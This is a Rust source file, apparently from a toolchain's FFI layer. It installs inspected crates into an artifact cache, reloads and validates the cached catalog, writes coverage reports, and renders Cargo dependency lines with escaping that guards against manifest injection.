/// # Errors
///
/// The decode diagnostic, the inspector's fail-closed refusal, or an
/// `IPE-F4412` write failure.
pub fn install_from_inspection(
    cache: &FfiCache,
    inspection_json: &str,
) -> Result<(PkgInfo, ArtifactPaths), Diagnostic> {
    let item = Installable::decode(inspection_json)?;
    let paths = cache.write_package(&item.pkg, &item.json)?;
    Ok((item.pkg, paths))
}

/// Write every proven-installable inspection of `items` into `cache`, all of them or none (see [`FfiCache::write_packages`]).
///
/// # Errors
///
/// As [`FfiCache::write_packages`].
pub fn install_set(
    cache: &FfiCache,
    items: Vec<Installable>,
) -> Result<Vec<(PkgInfo, ArtifactPaths)>, Diagnostic> {
    let packages: Vec<(&PkgInfo, &str)> = items
        .iter()
        .map(|item| (&item.pkg, item.json.as_str()))
        .collect();
    let paths = cache.write_packages(&packages)?;
    Ok(items.into_iter().map(|item| item.pkg).zip(paths).collect())
}

/// Write every proven-installable inspection of `items` into `cache` as [`install_set`] does.
///
/// What the write replaced is kept aside until the returned install is kept
/// or undone (see [`FfiCache::write_pending`]).
///
/// # Errors
///
/// As [`FfiCache::write_packages`].
pub fn install_set_pending(
    cache: &FfiCache,
    items: Vec<Installable>,
) -> Result<(Vec<PkgInfo>, PendingCacheChange), Diagnostic> {
    let packages: Vec<(&PkgInfo, &str)> = items
        .iter()
        .map(|item| (&item.pkg, item.json.as_str()))
        .collect();
    let install = cache.write_pending(&packages)?;
    Ok((items.into_iter().map(|item| item.pkg).collect(), install))
}

/// An inspection document proven installable: it decoded through the [`PkgInfo`] gate and its error channel is empty.
///
/// Only [`Installable::decode`] mints one, so a set handed to [`install_set`]
/// was wholly decoded and checked before any of it is written.
#[derive(Debug, Clone)]
pub struct Installable {
    /// The decoded package.
    pkg: PkgInfo,
    /// The wire text it decoded from, persisted as `<slug>.pkg.json`.
    json: String,
}

impl Installable {
    /// Decode `inspection_json` and refuse it when the inspector reported an error.
    ///
    /// The error channel is parsed at the boundary: a pkg-config missing-library
    /// signature becomes a typed [`Diagnostic::SystemLibraryNotFound`] carrying
    /// an actionable install hint; all other failures become a summarised
    /// [`Diagnostic::WireMalformed`].
    ///
    /// # Errors
    ///
    /// The decode diagnostic, or the inspector's fail-closed refusal.
    pub fn decode(inspection_json: &str) -> Result<Self, Diagnostic> {
        let pkg = PkgInfo::decode_json(inspection_json)?;
        refuse_inspector_errors(&pkg)?;
        Ok(Self {
            pkg,
            json: inspection_json.to_owned(),
        })
    }

    /// The decoded package.
    #[must_use]
    pub const fn pkg(&self) -> &PkgInfo {
        &self.pkg
    }
}

/// Refuse a package whose inspector error channel is non-empty: an unusable inspection never seeds a cache.
fn refuse_inspector_errors(pkg: &PkgInfo) -> Result<(), Diagnostic> {
    if !pkg.errors().is_empty() {
        // Parse the error channel at the boundary — the typed value is what the
        // caller and the CLI act on, not the raw string.
        if let Some(missing) = detect_missing_system_lib(pkg.errors()) {
            let install_hint = install_hint_for(&missing.system_lib);
            let crate_name = missing
                .crate_name
                .map_or_else(|| pkg.name().to_owned(), |name| name.as_str().to_owned());
            return Err(Diagnostic::SystemLibraryNotFound {
                system_lib: missing.system_lib,
                crate_name,
                install_hint,
            });
        }
        let summary = summarise_inspector_errors(pkg.errors());
        return Err(Diagnostic::WireMalformed {
            context: format!("crate `{}`", pkg.name()),
            defect: crate::diag::WireDefect::Json {
                detail: format!("the inspector failed: {summary}"),
            },
        });
    }
    Ok(())
}

// ── consumer manifest + installed-crate catalog ─────────────────────────────

/// Serialize the consumer manifest for one validated package: everything the
/// build-time catalog loader needs WITHOUT re-running inspection.
///
/// # Errors
///
/// Propagates the pinned-dep-line derivation failure (an unpinned dependency
/// is refused at install, never discovered at build).
pub fn emit_consumer_json(
    pkg: &PkgInfo,
    iface: &crate::interface::CrateInterface,
    cache: &FfiCache,
) -> Result<String, Diagnostic> {
    let bindings: Vec<serde_json::Value> = iface
        .bindings
        .iter()
        .map(|b| {
            let mut o = serde_json::Map::new();
            o.insert("refName".into(), b.ref_name.clone().into());
            o.insert("wrapperIdent".into(), b.wrapper_ident.clone().into());
            o.insert("arity".into(), b.arity.into());
            o.insert("sig".into(), b.sig.clone().into());
            if !b.transparent_params.is_none() {
                o.insert(
                    "transparentParams".into(),
                    serde_json::json!(b.transparent_params.slots()),
                );
            }
            if let Some(r) = &b.transparent_result {
                o.insert(
                    "transparentResult".into(),
                    serde_json::json!({ "typeName": r.type_name, "inResult": r.in_result }),
                );
            }
            serde_json::Value::Object(o)
        })
        .collect();
    let transparent: Vec<serde_json::Value> = iface
        .transparent_types
        .values()
        .map(crate::emit::transparent_type_json)
        .collect();
    let mut doc = serde_json::json!({
        "moduleName": iface.module_name,
        "kernelName": iface.kernel_name,
        "opaqueTypes": iface.opaque_types,
        "opaqueTypeIds": iface.opaque_type_ids,
        "defineTypes": iface.define_types,
        "cargoDeps": cargo_dep_lines(pkg, cache)?,
        "bindings": bindings,
    });
    if !transparent.is_empty()
        && let Some(map) = doc.as_object_mut()
    {
        map.insert("transparentTypes".into(), serde_json::json!(transparent));
    }
    let mut text = serde_json::to_string_pretty(&doc).unwrap_or_else(|_| "{}".to_owned());
    text.push('\n');
    Ok(text)
}

/// One installed crate's consumer-side view, loaded from the artifact cache.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct InstalledCrate {
    /// The module slug the crate is cached and emitted under (`semver`).
    pub slug: FfiSlug,
    /// Ipê module qualifier (`Rust.Semver`).
    pub module_name: String,
    /// Kernel-name prefix (`Rust_Semver`).
    pub kernel_name: String,
    /// The injectable Ipê interface module source.
    pub interface_source: String,
    /// The full `_bindings.rs` wrapper source.
    pub bindings_source: String,
    /// Opaque foreign type name → absolute Rust path.
    pub opaque_types: std::collections::BTreeMap<String, String>,
    /// Opaque foreign type name → canonical defining-path identity (see
    /// [`crate::interface::CrateInterface::opaque_type_ids`]). Empty for a
    /// cache written before identities existed — such a crate never unifies.
    pub opaque_type_ids: std::collections::BTreeMap<String, String>,
    /// The nominal names this crate's `[rust.define.struct/enum]` decls DEFINE
    /// (see [`crate::interface::CrateInterface::define_types`]). These live at
    /// `crate::ffi::<slug>::<Name>` in the emitted app crate, so `assemble_emit`
    /// renders their `foreign_types` path crate-locally rather than as an
    /// external `::crate::Path`.
    pub define_types: BTreeSet<String>,
    /// The transparent foreign types the interface surfaces (see
    /// [`crate::interface::CrateInterface::transparent_types`]) — the shapes
    /// the backend's conversion glue is assembled from.
    pub transparent_types: std::collections::BTreeMap<String, crate::transparency::TransparentType>,
    /// The typed `[dependencies]` entries the emitted app crate needs.
    pub cargo_deps: Vec<CargoDep>,
    /// The crate's own Cargo package name, the `[dependencies]` key its direct
    /// pin renders under, proven by the crate's inspection document.
    pub package_name: PackageName,
    /// Cargo package name → Rust lib identifier, for every dependency the
    /// crate's inspection resolved.
    ///
    /// The bridge between the two tables `assemble_emit` must keep in
    /// agreement: the `[dependencies]` key a pin renders under and the
    /// `::<ident>::` path root emitted code names.
    pub dep_idents: std::collections::BTreeMap<String, crate::naming::RustIdent>,
    /// The structured interface bindings (name, wrapper, arity, signature) —
    /// the data the catalog unification re-renders a demoted module from.
    pub bindings: Vec<crate::interface::InterfaceBinding>,
    /// Every wrapper fn identifier the interface forwards to.
    pub wrapper_idents: BTreeSet<String>,
    /// Rust lib ident → exact resolved version, from the crate's own
    /// inspection (its jail's lockfile). The unification's version guard
    /// refuses to collapse two nominals whose defining crate resolved to
    /// different versions across members.
    pub dep_versions: std::collections::BTreeMap<String, String>,
    /// The inspection facts an asserted call (`Rust.fn`, `Rust.Ffi.call`,
    /// `Rust.const`) is checked against.
    pub asserted_surface: AssertedSurface,
}

/// The inspection facts an asserted call is checked against.
///
/// An asserted target absent from these facts is refused: nothing else can
/// guarantee the emitted shim builds.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum AssertedSurface {
    /// The inspection document was not written at
    /// [`ipe_diagnostics::FFI_INSPECTION_SCHEMA`], so none of its facts is
    /// trusted for an asserted call.
    Outdated,
    /// Facts from a current inspection document.
    Recorded(RecordedFacts),
}

/// The facts of a current inspection document.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct RecordedFacts {
    /// Inspected crate-top-level free-function facts, keyed by fn name.
    pub fns: std::collections::BTreeMap<String, InspectedFnFact>,
    /// Inspected public-constant facts, keyed by the constant's crate-relative
    /// path (`consts::PI`).
    pub consts: std::collections::BTreeMap<String, InspectedConstFact>,
}

impl AssertedSurface {
    /// The facts `pkg` records, or [`AssertedSurface::Outdated`].
    #[must_use]
    pub fn of(pkg: &PkgInfo) -> Self {
        if pkg.inspection_schema() == ipe_diagnostics::FFI_INSPECTION_SCHEMA {
            Self::Recorded(RecordedFacts::of(pkg))
        } else {
            Self::Outdated
        }
    }
}

impl RecordedFacts {
    /// Crate-top-level FREE functions only (no receiver, no accessor shape, no
    /// generics) — the one function shape an asserted path can name. A function
    /// with a `callPath` lives in a submodule, so its bare name is not a
    /// top-level path's identity. Decode keeps one binding per name, so a
    /// receiver-less name appears once; a constant path recorded with two
    /// types is left out, never taking whichever came last.
    fn of(pkg: &PkgInfo) -> Self {
        let mut fns: std::collections::BTreeMap<String, InspectedFnFact> =
            std::collections::BTreeMap::new();
        for f in pkg.fns() {
            let is_free_fn = f.recv_type().is_empty()
                && f.method_name().is_empty()
                && f.call_path().is_empty()
                && f.generic().is_none()
                && matches!(f.shape(), crate::pkginfo::FnShape::Plain);
            if !is_free_fn {
                continue;
            }
            let signature = if f.is_substituted() {
                InspectedSig::Substituted
            } else {
                InspectedSig::of(f.params(), f.results().first())
            };
            fns.insert(
                f.name().to_owned(),
                InspectedFnFact {
                    signature,
                    effect: f.effect(),
                },
            );
        }
        let mut consts: std::collections::BTreeMap<String, InspectedConstFact> =
            std::collections::BTreeMap::new();
        let mut conflicted: BTreeSet<&str> = BTreeSet::new();
        for c in pkg.consts() {
            let fact = InspectedConstFact {
                ty: c.rust_type().to_owned(),
            };
            let recorded = consts
                .entry(c.path().to_owned())
                .or_insert_with(|| fact.clone());
            if *recorded != fact {
                conflicted.insert(c.path());
            }
        }
        for path in conflicted {
            consts.remove(path);
        }
        Self { fns, consts }
    }
}

impl InstalledCrate {
    /// The Rust lib identifier emitted code names the crate by.
    ///
    /// [`crate::naming::CrateLibIdent::of`] over the identifier the crate's
    /// own inspection resolved for its package name. `None` when that refuses
    /// the spelling, so a lookup by lib identifier finds nothing.
    #[must_use]
    pub fn lib_ident(&self) -> Option<crate::naming::RustIdent> {
        let name = &self.package_name;
        crate::naming::CrateLibIdent::of(name, self.dep_idents.get(name.as_str()))
            .ok()
            .map(crate::naming::CrateLibIdent::into_ident)
    }
}

/// One inspected free function's declared Rust surface, for the asserted-call
/// exact-carrier cross-check.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct InspectedFnFact {
    /// The declared Rust signature, or the record that the inspection
    /// declares none.
    pub signature: InspectedSig,
    /// The inspector's effect classification.
    pub effect: crate::pkginfo::Effect,
}

/// An inspected function's Rust signature as the inspection declares it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum InspectedSig {
    /// Every parameter and the result carry a declared Rust type
    /// ([`crate::pkginfo::Param::signature_rust_type`]), never the Ipê view.
    Declared {
        /// Parameter Rust types, in order.
        params: Vec<String>,
        /// The result Rust type, or `None` for a unit return.
        result: Option<String>,
    },
    /// Some parameter or the result carries no declared Rust type. The
    /// function is still recorded, so an assertion over it is refused rather
    /// than left unchecked.
    Undeclared,
    /// The recorded types include one the inspector chose for a generic
    /// parameter or an `impl Trait`.
    Substituted,
}

impl InspectedSig {
    /// The declared signature of `params` and `result`, or
    /// [`InspectedSig::Undeclared`] when any of them lacks a declared Rust type.
    #[must_use]
    pub fn of(params: &[crate::pkginfo::Param], result: Option<&crate::pkginfo::Param>) -> Self {
        let declared_params: Option<Vec<String>> = params
            .iter()
            .map(|p| p.signature_rust_type().map(str::to_owned))
            .collect();
        // `Some(None)`: no result to declare; `None`: a result with no `rustType`.
        let declared_result = result.map_or(Some(None), |r| {
            r.signature_rust_type().map(|ty| Some(ty.to_owned()))
        });
        match (declared_params, declared_result) {
            (Some(params), Some(result)) => Self::Declared { params, result },
            (None, _) | (_, None) => Self::Undeclared,
        }
    }
}

/// One inspected public constant's declared Rust surface, for the `Rust.const`
/// exact-carrier type cross-check.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct InspectedConstFact {
    /// The constant's Rust type, verbatim from the inspection (`f64`, `&str`).
    pub ty: String,
}

/// Load the catalog of a cache the caller created itself, reading by path.
///
/// An absent cache directory is an empty catalog. This reader follows links
/// and caps nothing, so it exists only for tests: production loads a
/// discovered cache through [`load_catalog_from`] over an owner-checked,
/// no-follow handle.
///
/// # Errors
///
/// As [`load_catalog_from`].
#[cfg(any(test, feature = "testing"))]
pub fn load_catalog(cache_root: &Path) -> Result<Vec<InstalledCrate>, Diagnostic> {
    if !cache_root.is_dir() {
        return Ok(Vec::new());
    }
    load_catalog_from(&PathCacheSource(cache_root))
}

/// A readable FFI cache directory the catalog loader draws its artifacts from.
///
/// The loader never touches the filesystem itself: every listing and read goes
/// through the source, so a caller holding the cache as an owner-checked,
/// no-follow directory handle keeps every read on that same handle.
pub trait CacheSource {
    /// The error a listing or read fails with; every loader diagnostic converts into it.
    type Error: From<Diagnostic>;

    /// The cache directory's path, used only to name artifacts in diagnostics.
    fn root(&self) -> &Path;

    /// The names of the entries directly inside the cache directory.
    ///
    /// # Errors
    ///
    /// When the directory cannot be listed.
    fn entry_names(&self) -> Result<Vec<String>, Self::Error>;

    /// The text of the artifact `name`, or `None` when no such entry exists.
    ///
    /// # Errors
    ///
    /// When the entry exists but cannot be read as a trusted artifact.
    fn read_artifact(&self, name: &str) -> Result<Option<String>, Self::Error>;
}

/// A cache read by path, following links, for a directory the caller owns outright.
#[cfg(any(test, feature = "testing"))]
struct PathCacheSource<'a>(&'a Path);

#[cfg(any(test, feature = "testing"))]
impl CacheSource for PathCacheSource<'_> {
    type Error = Diagnostic;

    fn root(&self) -> &Path {
        self.0
    }

    fn entry_names(&self) -> Result<Vec<String>, Diagnostic> {
        let io_err = |e: &std::io::Error| Diagnostic::ArtifactIo {
            path: self.0.to_string_lossy().into_owned(),
            detail: e.to_string(),
        };
        let mut names = Vec::new();
        for entry in std::fs::read_dir(self.0).map_err(|e| io_err(&e))? {
            let entry = entry.map_err(|e| io_err(&e))?;
            names.push(entry.file_name().to_string_lossy().into_owned());
        }
        Ok(names)
    }

    fn read_artifact(&self, name: &str) -> Result<Option<String>, Diagnostic> {
        let path = self.0.join(name);
        if !path.is_file() {
            return Ok(None);
        }
        std::fs::read_to_string(&path)
            .map(Some)
            .map_err(|e| Diagnostic::ArtifactIo {
                path: path.to_string_lossy().into_owned(),
                detail: e.to_string(),
            })
    }
}

/// Load every installed crate from a project's FFI artifact cache, read through `source`.
///
/// `<slug>.pkg.json` is the SOLE source of record: EVERY consumer-side view —
/// interface source, bindings source, module/kernel names, opaque maps, dep
/// lines — is RE-DERIVED by decoding it through the validated [`PkgInfo`]
/// gate and re-running the emitters. The sibling projection files (`.ipei`,
/// `consumer.json`, `<slug>.ipe`, `_bindings.rs`) are debug/watch artifacts
/// the loader never trusts, so a projection that diverges from the catalog
/// (torn write, mixed-run cache, hand edit) is inert by construction: a
/// member either exists in `pkg.json` or it does not exist anywhere. A
/// planted `_bindings.rs` cannot inject a wrapper body, because the emit
/// derives only from decode-validated newtypes (no raw type/path/selector
/// string reaches the rendered code); a tampered `pkg.json` re-runs the full
/// decode gate, so it can only ever produce injection-free wrappers or fail
/// closed.
///
/// Every `<slug>.consumer.json` names its slug, parsed through
/// [`FfiSlug::parse_canonical`]; one spelling outside that grammar refuses the
/// whole catalog, naming the file. The slug must be the one the document's
/// package name folds to, and a crate cached without its document is refused
/// with a reinstall hint.
///
/// # Errors
///
/// `IPE-F4412` for an unreadable artifact; a wire-defect diagnostic for a
/// cache file name that is no slug, a slug its package name does not fold to,
/// a crate cached without its inspection document, or a malformed inspection
/// document; any error `source` raises while listing or reading.
pub fn load_catalog_from<S: CacheSource>(source: &S) -> Result<Vec<InstalledCrate>, S::Error> {
    let mut slugs: Vec<FfiSlug> = Vec::new();
    for name in source.entry_names()? {
        let Some(raw) = name.strip_suffix(CONSUMER_SUFFIX) else {
            continue;
        };
        let slug = FfiSlug::parse_canonical(raw).map_err(|defect| Diagnostic::WireMalformed {
            context: format!("FFI cache file `{}`", source.root().join(&name).display()),
            defect: crate::diag::WireDefect::SlugFileName {
                got: raw.to_owned(),
                defect,
            },
        })?;
        slugs.push(slug);
    }
    slugs.sort();
    let mut out = Vec::with_capacity(slugs.len());
    for slug in slugs {
        out.push(load_installed_crate(source, slug)?);
    }
    Ok(out)
}

/// Load and validate ONE installed crate's artifacts (see [`load_catalog_from`]).
///
/// # Errors
///
/// As [`load_catalog_from`], scoped to this slug's artifacts.
fn load_installed_crate<S: CacheSource>(
    source: &S,
    slug: FfiSlug,
) -> Result<InstalledCrate, S::Error> {
    let cache = FfiCache {
        root: source.root().to_path_buf(),
    };
    let names = ArtifactNames::for_slug(&slug);
    let context = || {
        format!(
            "FFI cache file `{}`",
            cache.artifact_paths(&slug).pkg_json.display()
        )
    };
    let Some(pkg_text) = source.read_artifact(&names.pkg_json)? else {
        return Err(Diagnostic::WireMalformed {
            context: context(),
            defect: crate::diag::WireDefect::InspectionMissing {
                slug: slug.as_str().to_owned(),
            },
        }
        .into());
    };
    let pkg = PkgInfo::decode_json(&pkg_text)?;
    let folded = FfiSlug::of(pkg.name_pkg()).ok();
    if folded.as_ref() != Some(&slug) {
        return Err(Diagnostic::WireMalformed {
            context: context(),
            defect: crate::diag::WireDefect::SlugMismatch {
                slug: slug.as_str().to_owned(),
                name: pkg.name().to_owned(),
            },
        }
        .into());
    }
    installed_crate_from_pkg(slug, &pkg, &cache).map_err(Into::into)
}

/// Re-derive one installed crate's whole consumer-side view from its
/// validated inspection document — the single constructor both the catalog
/// loader and the asserted-call tests build from.
///
/// # Errors
/// A wire-defect diagnostic when a dependency line cannot be rendered.
pub fn installed_crate_from_pkg(
    slug: FfiSlug,
    pkg: &PkgInfo,
    cache: &FfiCache,
) -> Result<InstalledCrate, Diagnostic> {
    let mut dep_versions: std::collections::BTreeMap<String, String> =
        std::collections::BTreeMap::new();
    let mut dep_idents: std::collections::BTreeMap<String, crate::naming::RustIdent> =
        std::collections::BTreeMap::new();
    for dep in pkg.transitive_deps() {
        dep_versions.insert(
            dep.ident.as_str().to_owned(),
            dep.version.as_str().to_owned(),
        );
        dep_idents.insert(dep.name.as_str().to_owned(), dep.ident.clone());
    }
    let iface = crate::interface::crate_interface(pkg);
    let bindings_source = crate::bindings::emit_bindings(pkg);
    let wrapper_idents: BTreeSet<String> = iface
        .bindings
        .iter()
        .map(|b| b.wrapper_ident.clone())
        .collect();
    Ok(InstalledCrate {
        slug,
        module_name: iface.module_name,
        kernel_name: iface.kernel_name,
        interface_source: iface.source,
        bindings_source,
        opaque_types: iface.opaque_types,
        opaque_type_ids: iface.opaque_type_ids,
        define_types: iface.define_types,
        transparent_types: iface.transparent_types,
        cargo_deps: cargo_deps(pkg, cache)?,
        package_name: pkg.name_pkg().clone(),
        dep_idents,
        bindings: iface.bindings,
        wrapper_idents,
        dep_versions,
        asserted_surface: AssertedSurface::of(pkg),
    })
}

// ── coverage report (the over-drop keystone made visible) ───────────────────

/// The `coverage.md` artifact: what was bound, what was refused, and why —
/// including the per-binding interface skips (the over-drop keystone is only
/// visible if EVERY drop layer reports).
#[must_use]
pub fn emit_coverage(
    pkg: &PkgInfo,
    interface_skips: &[crate::interface::SkippedBinding],
) -> String {
    use std::fmt::Write;
    let mut out = format!(
        "# FFI coverage — `{}` {}\n\nBound functions: {}\n",
        pkg.name(),
        pkg.version(),
        pkg.fns().len()
    );
    if pkg.dropped().is_empty() {
        out.push_str("Dropped bindings: none\n");
    } else {
        // Writing into a String is infallible.
        let _ = writeln!(out, "Dropped bindings: {}\n", pkg.dropped().len());
        out.push_str("| Reason |\n|---|\n");
        for d in pkg.dropped() {
            let _ = writeln!(out, "| {d} |");
        }
    }
    if !interface_skips.is_empty() {
        let _ = writeln!(
            out,
            "\n## Interface skips ({} — wrapper exists or was refused; not importable)\n",
            interface_skips.len()
        );
        out.push_str("| Binding | Reason |\n|---|---|\n");
        for s in interface_skips {
            let _ = writeln!(out, "| {} | {} |", s.ref_name, s.reason);
        }
    }
    let types = pkg.foreign_types();
    if !types.transparent().is_empty() || !types.opaque_reasons().is_empty() {
        out.push_str("\n## Foreign types — the per-type representation decision\n\n");
        out.push_str("| Type | Representation | Why |\n|---|---|---|\n");
        for t in types.transparent().values() {
            let repr = match t {
                crate::transparency::TransparentType::Struct { .. } => "transparent record",
                crate::transparency::TransparentType::Enum { .. } => "transparent closed union",
            };
            let _ = writeln!(
                out,
                "| {} | {repr} | every member an identity carrier, member set a stable contract |",
                t.name()
            );
        }
        for r in types.opaque_reasons() {
            let _ = writeln!(out, "| {} | opaque handle | {} |", r.name, r.reason);
        }
    }
    if !pkg.notes().is_empty() {
        out.push_str("\n## Inspector notes\n\n");
        for note in pkg.notes() {
            let _ = writeln!(out, "- {note}");
        }
    }
    out
}

// ── dynamic manifest lines ──────────────────────────────────────────────────

/// One `[dependencies]` entry of the emitted app crate, typed.
///
/// Every bare value spliced into the rendered line is a decode-validated
/// newtype whose charset gate excludes TOML metacharacters: the key is a
/// [`PackageName`] (`[A-Za-z0-9_-]+`, alphabetic-first), the pin a
/// [`CrateVersion`], and each feature a [`FeatureName`]. The wrapper path is a
/// [`crate::pkginfo::JailedWrapperDir`] (proven inside the project root, its
/// `Cargo.toml` naming the key) and is the one free-text value: it is rendered
/// only through [`toml_basic_string`], which escapes every character a TOML
/// basic string cannot hold raw. No `"`-and-newline payload can close a string
/// and inject manifest content.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum CargoDep {
    /// A registry crate pinned to one exact version.
    Registry {
        /// The dependency key.
        name: PackageName,
        /// The exact pinned version (never empty).
        version: CrateVersion,
        /// The enabled features, rendered in this order.
        features: Vec<FeatureName>,
    },
    /// An author-supplied wrapper crate bound by `path`.
    ///
    /// The dependency key is the `[package] name` of the wrapper's own
    /// `Cargo.toml`, carried by the jailed directory, so the key cargo resolves
    /// and the crate it finds at the path cannot disagree.
    Wrapper {
        /// The wrapper directory, proven inside the project root.
        dir: crate::pkginfo::JailedWrapperDir,
        /// The enabled features, rendered in this order.
        features: Vec<FeatureName>,
    },
}

impl CargoDep {
    /// The dependency key.
    #[must_use]
    pub const fn name(&self) -> &PackageName {
        match self {
            Self::Registry { name, .. } => name,
            Self::Wrapper { dir, .. } => dir.package(),
        }
    }

    /// The enabled features.
    #[must_use]
    pub const fn features(&self) -> &[FeatureName] {
        match self {
            Self::Registry { features, .. } | Self::Wrapper { features, .. } => features.as_slice(),
        }
    }

    /// Render the `[dependencies]` line.
    ///
    /// The single renderer: a registry pin is `name = "=VER"` or
    /// `name = { version = "=VER", features = ["a", "b"] }`; a wrapper is
    /// `name = { path = "DIR" }` or `name = { path = "DIR", features = [...] }`.
    #[must_use]
    pub fn render(&self) -> String {
        let quoted: Vec<String> = self
            .features()
            .iter()
            .map(|f| format!("\"{}\"", f.as_str()))
            .collect();
        let name = self.name().as_str();
        match (self, quoted.is_empty()) {
            (Self::Registry { version, .. }, true) => {
                format!("{name} = \"={}\"", version.as_str())
            }
            (Self::Registry { version, .. }, false) => format!(
                "{name} = {{ version = \"={}\", features = [{}] }}",
                version.as_str(),
                quoted.join(", ")
            ),
            (Self::Wrapper { dir, .. }, true) => {
                format!("{name} = {{ path = {} }}", toml_basic_string(dir.as_str()))
            }
            (Self::Wrapper { dir, .. }, false) => format!(
                "{name} = {{ path = {}, features = [{}] }}",
                toml_basic_string(dir.as_str()),
                quoted.join(", ")
            ),
        }
    }

    /// Parse a stored dependency line as a registry pin.
    ///
    /// Only the exact registry-pin grammar [`CargoDep::render`] emits is
    /// accepted: the parsed value must re-render to the input byte for byte.
    /// A line carries no inspection document to prove a wrapper crate's
    /// source, so a `path` line has no proof it sits inside the project and
    /// is refused with every other shape.
    ///
    /// # Errors
    ///
    /// [`crate::diag::WireDefect::LegacyDependencyLine`] for any line outside
    /// the grammar, an empty version, or a key, version, or feature failing
    /// its charset gate.
    pub fn parse_registry_line(line: &str) -> Result<Self, crate::diag::WireDefect> {
        let refuse = || crate::diag::WireDefect::LegacyDependencyLine {
            got: line.to_owned(),
        };
        let (name, value) = line.split_once(" = ").ok_or_else(refuse)?;
        let (version, features) = registry_value_parts(value).ok_or_else(refuse)?;
        if version.is_empty() {
            return Err(refuse());
        }
        let dep = Self::Registry {
            name: PackageName::parse(name).map_err(|_| refuse())?,
            version: CrateVersion::parse(version).map_err(|_| refuse())?,
            features: features
                .into_iter()
                .map(|f| FeatureName::parse(f).map_err(|_| refuse()))
                .collect::<Result<Vec<_>, _>>()?,
        };
        if dep.render() == line {
            Ok(dep)
        } else {
            Err(refuse())
        }
    }
}

/// Render `text` as a TOML basic string, quotes included.
///
/// `"` and `\` are backslash-escaped, the named controls use their short
/// escapes, and every other control character (C0, DEL, C1) is a `\uXXXX`
/// escape, so the result parses back to exactly `text` whatever it holds.
fn toml_basic_string(text: &str) -> String {
    use std::fmt::Write as _;
    let mut out = String::with_capacity(text.len().saturating_add(2));
    out.push('"');
    for c in text.chars() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\u{8}' => out.push_str("\\b"),
            '\t' => out.push_str("\\t"),
            '\n' => out.push_str("\\n"),
            '\u{c}' => out.push_str("\\f"),
            '\r' => out.push_str("\\r"),
            c if c.is_control() => {
                let _ = write!(out, "\\u{:04X}", u32::from(c));
            }
            c => out.push(c),
        }
    }
    out.push('"');
    out
}

/// Split a registry-pin value into its version text and quoted feature names.
///
/// `"=VER"` or `{ version = "=VER", features = ["a", "b"] }`; `None` for any
/// other shape.
fn registry_value_parts(value: &str) -> Option<(&str, Vec<&str>)> {
    let bare = value
        .strip_prefix("\"=")
        .and_then(|rest| rest.strip_suffix('"'))
        .map(|version| (version, Vec::new()));
    bare.or_else(|| {
        let body = value.strip_prefix("{ version = \"=")?.strip_suffix("] }")?;
        let (version, features) = body.split_once("\", features = [")?;
        let features = features
            .split(", ")
            .map(|f| f.strip_prefix('"')?.strip_suffix('"'))
            .collect::<Option<Vec<_>>>()?;
        Some((version, features))
    })
}

/// The `[dependencies]` entries a program using this crate's bindings needs.
///
/// One exact pinned version per resolved crate — never a guessed name,
/// never `"*"` — with the effective feature set on the primary crate. A
/// wrapper crate is jailed to `cache`'s project root and bound by its
/// [`crate::pkginfo::JailedWrapperDir`]. Registry pins are sorted by rendered
/// line.
///
/// # Errors
///
/// A dep with no resolved version fails loudly (an unpinned line would be
/// an under-bind waiting to happen); a wrapper crate that does not resolve
/// inside the project root, or to a renderable directory, or whose
/// `Cargo.toml` does not name the installed package, is refused.
pub fn cargo_deps(pkg: &PkgInfo, cache: &FfiCache) -> Result<Vec<CargoDep>, Diagnostic> {
    let missing_version = |name: &str| Diagnostic::WireMalformed {
        context: format!("transitive dep `{name}`"),
        defect: crate::diag::WireDefect::Json {
            detail: "missing resolved version (an unpinned dependency line is forbidden)"
                .to_owned(),
        },
    };
    match pkg.source() {
        // An author-supplied wrapper crate is bound by PATH, never a registry
        // pin: the emitted app crate depends on the local wrapper directory. Its
        // own transitive deps resolve through the wrapper's `Cargo.toml`, so the
        // single path entry is the whole dependency surface the app needs to add.
        crate::pkginfo::PkgSource::Wrapper(path) => {
            let refuse = |defect| Diagnostic::WireMalformed {
                context: format!("wrapper crate `{}`", pkg.name()),
                defect,
            };
            let dir = path.jail(cache.project_root()?).map_err(refuse)?;
            // The Cargo `[dependencies]` KEY is the wrapper's own
            // `[package] name`, which must be the installed package's name: a
            // wrapper edited after install to another name would otherwise bind
            // bindings generated for one crate to a different one.
            if dir.package() != pkg.name_pkg() {
                return Err(refuse(crate::diag::WireDefect::WrapperManifest {
                    got: path.as_str().to_owned(),
                    defect: crate::diag::WrapperManifestDefect::PackageNameMismatch {
                        expected: pkg.name().to_owned(),
                        found: dir.package().as_str().to_owned(),
                    },
                }));
            }
            Ok(vec![CargoDep::Wrapper {
                dir,
                features: pkg.features().to_vec(),
            }])
        }
        crate::pkginfo::PkgSource::Registry if pkg.transitive_deps().is_empty() => {
            // No probe metadata: pin the primary crate from the package header.
            // The dependency KEY is the charset-gated package name, never
            // `pkg_path`.
            if pkg.version().is_empty() {
                return Err(missing_version(pkg.name()));
            }
            Ok(vec![CargoDep::Registry {
                name: pkg.name_pkg().clone(),
                version: pkg.crate_version().clone(),
                features: pkg.features().to_vec(),
            }])
        }
        crate::pkginfo::PkgSource::Registry => {
            let mut deps = Vec::new();
            for dep in pkg.transitive_deps() {
                // The probe scaffold is dropped at the `PkgInfo` decode
                // boundary, so every `TransitiveDep` reaching here is a real
                // registry package.
                if dep.version.is_empty() {
                    return Err(missing_version(dep.name.as_str()));
                }
                // The primary crate carries the effective feature set rustdoc
                // succeeded with. Matched on the REGISTRY package NAME, not the
                // lib ident: a crate whose lib renames its target
                // (`async-stripe` → lib `stripe`) has `dep.ident = "stripe"` but
                // `dep.name = "async-stripe" = pkg.name()`, and the `Cargo.toml`
                // key is the package name — so matching on ident would drop the
                // feature set and ship a manifest missing a mandatory runtime
                // feature (a cargo build-script failure).
                let features = if dep.name.as_str() == pkg.name() {
                    pkg.features().to_vec()
                } else {
                    Vec::new()
                };
                deps.push(CargoDep::Registry {
                    name: dep.name.clone(),
                    version: dep.version.clone(),
                    features,
                });
            }
            deps.sort_by_cached_key(CargoDep::render);
            Ok(deps)
        }
    }
}

